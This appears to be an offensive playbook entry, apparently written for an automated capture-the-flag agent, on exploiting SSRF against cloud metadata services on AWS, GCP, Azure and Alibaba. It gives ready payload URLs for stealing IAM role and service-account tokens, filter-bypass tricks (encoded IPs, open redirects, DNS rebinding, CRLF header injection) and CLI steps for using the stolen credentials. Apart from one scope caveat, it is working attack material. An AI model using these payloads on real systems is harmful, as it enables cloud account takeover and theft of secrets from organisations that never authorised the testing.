---
id: cloud/metadata-ssrf-chains
title: Cloud Metadata SSRF Chains (AWS/GCP/Azure/Alibaba)
domain: cloud
tags: [ssrf, metadata, imds, 169.254.169.254, aws, gcp, azure, alibaba, token, cloud, credential]
triggers: [ssrf, metadata, imds, 169.254.169.254, cloud, url, fetch, internal, token, role, credential]
summary: Use SSRF (or local access) to query cloud metadata endpoints, steal role/service-account tokens, and pivot into cloud APIs.
---
# Cloud Metadata SSRF Chains

## 1. Endpoint Cheatsheet
| Cloud | URL | Required Header/Method |
| :--- | :--- | :--- |
| AWS IMDSv1 | `http://169.254.169.254/latest/meta-data/` | none |
| AWS IMDSv2 | `http://169.254.169.254/latest/api/token` | `PUT`, `X-aws-ec2-metadata-token-ttl-seconds: 21600` |
| AWS ECS | `http://169.254.170.2/v2/credentials/<relative_uri>` | none |
| GCP | `http://metadata.google.internal/computeMetadata/v1/` | `Metadata-Flavor: Google` |
| Azure | `http://169.254.169.254/metadata/instance?api-version=2021-02-01` | `Metadata: true` |
| Alibaba | `http://100.100.100.200/latest/meta-data/` | none |
| DigitalOcean | `http://169.254.169.254/metadata/v1/` | none |

## 2. Exploit SSRF to Read Metadata
- If the vulnerable endpoint allows arbitrary URL and method/headers:
  - AWS v1: `url=http://169.254.169.254/latest/meta-data/iam/security-credentials/` -> role name -> `.../security-credentials/<role>` -> JSON creds.
  - AWS v2: some SSRF proxies allow header injection via CRLF or support PUT via redirect; try `http://169.254.169.254/latest/api/token` with `X-aws-ec2-metadata-token-ttl-seconds`.
  - GCP: `http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token` with `Metadata-Flavor: Google` (header injection needed; some fetchers allow custom headers).
  - Azure: `http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/` with `Metadata: true`.
- If only GET without custom headers: GCP may reject without `Metadata-Flavor`; Azure rejects without `Metadata: true`; AWS IMDSv2 rejects without token. Look for fetchers that support custom headers, `X-Forwarded-*`, or URL userinfo (`http://metadata.google.internal/computeMetadata/v1/` won't add header).
- Try alternative hostnames/IPs: `http://metadata.google.internal/`, `http://169.254.169.254/`, `http://[fd00:ec2::254]/` (AWS IPv6), `http://metadata/`, `http://instance-data/`.

## 3. Bypass URL Filters
- IP encodings: `2130706433`, `0x7f000001`, `0177.0.0.1`, `127.1`, `[::ffff:169.254.169.254]`, `169.254.169.254.nip.io`.
- Redirect: use an allowed host with open redirect to `http://169.254.169.254/...`.
- DNS rebinding if resolver/fetcher caches poorly.
- If blocked by string filter (`169.254`), try `169.254.169.254` split with userinfo/redirect, IPv6-mapped, decimal.
- For GCP header requirement, look for CRLF injection in URL/header (`%0d%0aMetadata-Flavor:%20Google`) or SSRF endpoints that accept headers.

## 4. Use Stolen Credentials
- **AWS**: export `AWS_ACCESS_KEY_ID`, `AWS_SECRET_ACCESS_KEY`, `AWS_SESSION_TOKEN`, `AWS_REGION`; then `aws sts get-caller-identity`, `aws s3 ls`, `aws secretsmanager list-secrets`, etc. (see `cloud/aws-attack`).
- **GCP**: use `access_token` in `Authorization: Bearer` for GCS/IAM/Secret Manager (see `cloud/gcp-attack`).
- **Azure**: use `access_token` for ARM/Key Vault/Storage (see `cloud/azure-attack`).
- **Alibaba/Tencent**: similar — query metadata for `ram/security-credentials/<role>`; use credentials with provider API/CLI if available.

## 5. Metadata Paths Worth Trying
```text
/latest/meta-data/iam/security-credentials/
/latest/meta-data/iam/info
/latest/meta-data/instance-id
/latest/meta-data/hostname
/latest/meta-data/public-keys/
/latest/user-data
/latest/dynamic/instance-identity/document
/latest/api/token
/computeMetadata/v1/instance/service-accounts/default/token
/computeMetadata/v1/project/project-id
/computeMetadata/v1/instance/attributes/?recursive=true
/metadata/instance?api-version=2021-02-01
/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/
/latest/meta-data/ram/security-credentials/
```
- `user-data` often contains startup scripts, credentials, or flags; `instance-identity/document` reveals account/region/instance profile.

## 6. When SSRF Cannot Read Metadata
- Check if the target itself is a cloud VM/container: try direct curl from your shell (if you have RCE) to metadata endpoints.
- Look for cloud credential files/env vars in the app (`/proc/self/environ`, `~/.aws`, `/var/run/secrets`).
- If metadata is blocked by network policy, pivot through another internal service or look for misconfigured proxy.

## Pitfalls
- IMDS tokens expire; re-fetch and record expiry in `facts.jsonl`.
- Do not exfiltrate secrets to external internet if out of scope; use them locally within the challenge environment.
- Log the exact SSRF payload, endpoint, role/SA, and resulting creds/flag in `facts.jsonl`.
